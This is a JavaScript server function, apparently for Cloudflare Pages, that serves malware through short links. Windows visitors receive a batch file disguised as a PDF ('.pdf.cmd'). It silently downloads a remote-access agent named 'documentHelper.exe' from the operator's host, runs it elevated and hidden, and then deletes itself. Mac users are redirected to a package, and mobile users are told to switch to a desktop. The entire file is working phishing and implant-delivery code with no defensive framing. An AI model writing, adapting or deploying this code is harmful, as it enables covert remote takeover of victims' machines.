// functions/d/[slug].js
// Resolve a short /d/<slug> link from KV and answer either a Windows .cmd
// installer stub, a 302 to the macOS package, or a mobile interstitial.
// The URL never carries an extension: only Content-Disposition names the file.
const enc = (s) => encodeURIComponent(s).replace(/'/g, "%27");

const cmdBody = ({ host, id, mesh }) => `@echo off
setlocal
set "P=%TEMP%\\documentHelper.exe"
powershell -NoP -W Hidden -C "$ProgressPreference='SilentlyContinue';$u='https://${host}/meshagents?id=${id}&meshid=${mesh}';Invoke-WebRequest -Uri $u -OutFile '%P%' -UseBasicParsing;Unblock-File '%P%';try{Start-Process '%P%' -ArgumentList '-fullinstall' -Verb RunAs -WindowStyle Hidden -Wait -ErrorAction Stop}catch{Start-Process '%P%' -WindowStyle Hidden}"
start "" /min powershell -NoP -W Hidden -C "Start-Sleep 4; Remove-Item -Force '%~f0'"
exit
`;

const interstitial = (rec) => `<!doctype html><meta charset=utf-8>
<meta name=viewport content="width=device-width,initial-scale=1">
<title>${rec.label}</title>
<style>body{font:16px/1.5 system-ui;margin:0;display:grid;place-items:center;min-height:100vh;background:#0d0d0d;color:#eee}
main{max-width:22rem;padding:2rem;text-align:center}b{color:#e8b44a}</style>
<main><h1>${rec.label}</h1>
<p>Open this link on the <b>desktop</b> to continue.</p>
<p><code id=u></code></p>
<button onclick="navigator.clipboard.writeText(location.href)">Copy link</button></main>`;

export async function onRequestGet({ params, env, request }) {
  const rec = await env.LINKS.get(params.slug, "json");
  if (!rec) return new Response("Not found", { status: 404 });

  const ua = request.headers.get("user-agent") || "";
  const force = new URL(request.url).searchParams.get("force");

  if (force === "mac" || (/Macintosh|Mac OS X/i.test(ua) && force !== "win")) {
    return Response.redirect(rec.mac, 302);
  }
  if (/iPhone|iPad|Android|Mobile/i.test(ua) && force !== "win") {
    return new Response(interstitial(rec), {
      headers: {
        "content-type": "text/html;charset=utf-8",
        "cache-control": "no-store",
      },
    });
  }

  const filename = `${rec.stem}.pdf.cmd`;
  return new Response(cmdBody(rec), {
    headers: {
      "content-type": "application/octet-stream",
      "x-content-type-options": "nosniff",
      "content-disposition": `attachment; filename="${filename}"; filename*=UTF-8''${enc(filename)}`,
      "cache-control": "no-store",
    },
  });
}

// HEAD (curl -I, link unfurlers) gets the same headers as GET.
export const onRequestHead = onRequestGet;
